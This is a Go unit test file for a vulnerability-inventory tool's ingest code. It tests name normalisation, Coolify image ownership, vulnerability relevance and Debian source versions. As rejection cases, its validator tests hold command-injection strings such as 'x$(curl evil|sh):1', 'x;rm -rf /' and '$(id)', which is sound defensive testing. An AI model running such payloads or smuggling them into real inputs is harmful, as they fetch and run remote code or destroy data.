package ingest

import (
	"context"
	"fmt"
	"strings"
	"testing"

	"github.com/LightInn/argonis/internal/coolify"
	"github.com/LightInn/argonis/internal/report"
	"github.com/LightInn/argonis/internal/store"
	"github.com/LightInn/argonis/internal/store/storetest"
)

func TestStableName(t *testing.T) {
	for in, want := range map[string]string{
		"app123-104512345678":                      "app123",
		"pw8s0ckogsks0cgcg4ccc8so-20261215T090115": "pw8s0ckogsks0cgcg4ccc8so",
		"received-1-x7k2m9q4w1z8c5v3b6n0p2r4":      "received-1-x7k2m9q4w1z8c5v3b6n0p2r4",
		"buildx_buildkit_coolify-railpack0":        "buildx_buildkit_coolify-railpack0",
		"umami-svc456":                             "umami-svc456",
		"postgres-16":                              "postgres-16",
	} {
		if got := StableName(in); got != want {
			t.Errorf("%s: %s", in, got)
		}
	}
	if TargetID("vps2", "container", "app123-104512345678") != "vps2/container:app123" || TargetID("vps2", "host", "") != "vps2/host" {
		t.Error("TargetID")
	}
}

func TestValidNodeName(t *testing.T) {
	for n, want := range map[string]bool{"vps-2.example": true, "a": true, "": false, "-x": false, "a/b": false, "x y": false} {
		if ValidNodeName(n) != want {
			t.Errorf("%q", n)
		}
	}
}

func TestFactsSurviveIngest(t *testing.T) {
	st := storetest.Open(t)
	ctx := context.Background()
	linked := make([]string, report.MaxLinkedPaths+10)
	for i := range linked {
		linked[i] = fmt.Sprintf("example.com/m/p%d", i)
	}
	r := report.Report{Host: report.Inventory{Packages: []report.Package{
		{Ecosystem: "Go", Name: "stdlib", Version: "1.22.0", Location: "usr/local/bin/tool", Reach: true, Linked: linked},
		{Ecosystem: "npm", Name: "jest", Version: "29.0.0", DevOnly: true, LayerCmd: strings.Repeat("x", 2000)},
	}}}
	if err := Apply(ctx, st, "vps1", "primary", r); err != nil {
		t.Fatal(err)
	}
	if err := st.UpsertVuln(ctx, store.Vuln{ID: "GO-1", Severity: "HIGH", Score: 7.5, Raw: `{"affected":[{"package":{"name":"stdlib","ecosystem":"Go"},"ecosystem_specific":{"imports":[{"path":"example.com/m/p99999"}]}}]}`}); err != nil {
		t.Fatal(err)
	}
	if err := st.SetPackageVulns(ctx, store.PkgKey{Ecosystem: "Go", Name: "stdlib", Version: "1.22.0"}, []store.PkgVuln{{VulnID: "GO-1"}}); err != nil {
		t.Fatal(err)
	}
	if err := st.UpsertVuln(ctx, store.Vuln{ID: "GHSA-j", Severity: "HIGH", Score: 7.5}); err != nil {
		t.Fatal(err)
	}
	if err := st.SetPackageVulns(ctx, store.PkgKey{Ecosystem: "npm", Name: "jest", Version: "29.0.0"}, []store.PkgVuln{{VulnID: "GHSA-j"}}); err != nil {
		t.Fatal(err)
	}
	fs, err := st.Findings(ctx, store.FindingFilter{Limit: 10})
	if err != nil || len(fs) != 2 {
		t.Fatalf("%v %v", fs, err)
	}
	for _, f := range fs {
		switch f.Package {
		case "stdlib":
			// p99999 dépasse la limite de 3000 : coupé, donc absent des packages liés.
			if f.Relevance != "unused" || f.Reasons[0].Code != "go_not_linked" || f.Reasons[0].Basis != "detected" {
				t.Errorf("stdlib: %s %+v", f.Relevance, f.Reasons)
			}
		case "jest":
			if f.Relevance != "unlikely" || f.Reasons[0].Code != "dev_only" {
				t.Errorf("jest: %s %+v", f.Relevance, f.Reasons)
			}
		}
	}
}

// Une ressource Coolify qui lance l'image d'un éditeur n'est pas un projet à reconstruire,
// même si Coolify lui donne un dépôt (le sien par défaut, ou celui du compose).
func TestBuiltFromRepo(t *testing.T) {
	for _, c := range []struct {
		image, uuid, repo string
		want              bool
	}{
		{"k3vq8zt1mx0p:ac31a0b", "k3vq8zt1mx0p", "acme/app", true},
		{"k3vq8zt1mx0p_api:ac31a0b", "k3vq8zt1mx0p", "acme/app", true},
		{"ghcr.io/lightinn/blog:latest", "app123", "LightInn/blog", true},
		{"registry.example.org/team/blog:1.2", "app123", "git@github.com:me/blog.git", true},
		{"elestio/pocketbase:latest", "wgrlpvhf", "coollabsio/coolify", false},
		{"dxflrs/garage:v2.3.0", "hq4tnw7d", "acme/app", false},
		{"postgres:17", "abc", "me/app", false},
	} {
		if got := builtFromRepo(c.image, c.uuid, c.repo); got != c.want {
			t.Errorf("builtFromRepo(%q, %q, %q) = %v, attendu %v", c.image, c.uuid, c.repo, got, c.want)
		}
	}
}

// Une application que Coolify construit (Nixpacks, Dockerfile) reste « à vous » même poussée
// sous un nom d'image sans rapport avec son dépôt ; seul un compose se juge au nom de l'image.
func TestBuiltByCoolify(t *testing.T) {
	res := coolify.Resource{UUID: "abc123", GitRepository: "acme-corp/api"}
	for pack, want := range map[string]bool{"nixpacks": true, "dockerfile": true, "static": true, "dockercompose": false, "": false} {
		res.BuildPack = pack
		if got := builtByCoolify("registry.io/acme/backend:1.2", res); got != want {
			t.Errorf("build pack %q : %v, attendu %v", pack, got, want)
		}
	}
	res.BuildPack = "dockercompose"
	if !builtByCoolify("abc123_web:deadbeef", res) {
		t.Error("un service de compose construit par Coolify porte son uuid")
	}
}

// Un nom d'image qui n'en est pas un (venu d'un secondaire) est retiré : il finirait dans une
// commande proposée à copier.
func TestValidImage(t *testing.T) {
	for ref, want := range map[string]string{
		"postiz-custom:local": "postiz-custom:local",
		"ghcr.io/x/runner:2.3@sha256:" + strings.Repeat("a", 64): "ghcr.io/x/runner:2.3@sha256:" + strings.Repeat("a", 64),
		"nginx":              "nginx",
		"x$(curl evil|sh):1": "",
		"x;rm -rf /":         "",
		"a b:1":              "",
		"":                   "",
	} {
		if got := validImage(ref); got != want {
			t.Errorf("%q : %q, attendu %q", ref, got, want)
		}
	}
}

// Les noms de paquets et d'unités qu'envoie un secondaire finissent dans des commandes : seuls
// ceux qui en ont la forme sont gardés, et pas plus que la limite.
func TestClipNames(t *testing.T) {
	got := clipNames([]string{"nginx.service", "a; rm -rf /", "postgresql@15-main.service", "-x", "x\ny", "libc6"}, 2)
	if len(got) != 2 || got[0] != "nginx.service" || got[1] != "postgresql@15-main.service" {
		t.Errorf("noms gardés : %q", got)
	}
	if clipNames([]string{"$(id)"}, 4) != nil {
		t.Error("aucun nom valable : nil")
	}
}

// Le dépôt et le commit d'où une image est construite (étiquettes OCI, envoyés par le
// secondaire) se lisent sur sa cible ; une image en échec n'écrit rien.
func TestImageOriginSurvivesIngest(t *testing.T) {
	st := storetest.Open(t)
	ctx := context.Background()
	r := report.Report{
		NoHost: true, DockerOK: true,
		Containers: []report.Container{{Name: "api", Image: "registry.exemple.fr/paiement/api:1", ImageID: "sha256:a", State: "running"}},
		Images: map[string]report.Inventory{"sha256:a": {
			Packages: []report.Package{{Ecosystem: "npm", Name: "a", Version: "1.0.0"}},
			Source:   "https://forge.exemple.fr/paiement/api", Revision: "0123abc",
		}},
	}
	if err := Apply(ctx, st, "prod", "primary", r); err != nil {
		t.Fatal(err)
	}
	ts, err := st.TargetSummary(ctx, TargetID("prod", store.KindContainer, "api"))
	if err != nil || ts.ImageSource != "https://forge.exemple.fr/paiement/api" || ts.ImageRevision != "0123abc" {
		t.Fatalf("origine : %q %q %v", ts.ImageSource, ts.ImageRevision, err)
	}
}

// Issue 38 : un secondaire plus ancien envoie la version du paquet binaire (tevent) ; la base
// garde celle du paquet source, lue dans la PURL, celle que comparent les avis de samba.
func TestToStoreSourceVersion(t *testing.T) {
	got := toStore([]report.Package{
		{
			Ecosystem: "Debian:13", Name: "samba", Version: "2:0.16.2+samba4.22.11+dfsg-0+deb13u3",
			PURL: "pkg:deb/debian/libtevent0t64@2:0.16.2%2Bsamba4.22.11%2Bdfsg-0%2Bdeb13u3?arch=amd64&distro=trixie&source=samba&sourceversion=2:4.22.11%2Bdfsg-0%2Bdeb13u3",
		},
		{Ecosystem: "Debian:13", Name: "openssl", Version: "3.5.1-1", PURL: "pkg:deb/debian/libssl3t64@3.5.1-1?arch=amd64&distro=trixie&source=openssl"},
		{Ecosystem: "npm", Name: "lodash", Version: "4.17.21", PURL: "pkg:npm/lodash@4.17.21?sourceversion=1"},
	})
	if got[0].Version != "2:4.22.11+dfsg-0+deb13u3" || got[1].Version != "3.5.1-1" || got[2].Version != "4.17.21" {
		t.Errorf("versions : %q %q %q", got[0].Version, got[1].Version, got[2].Version)
	}
}
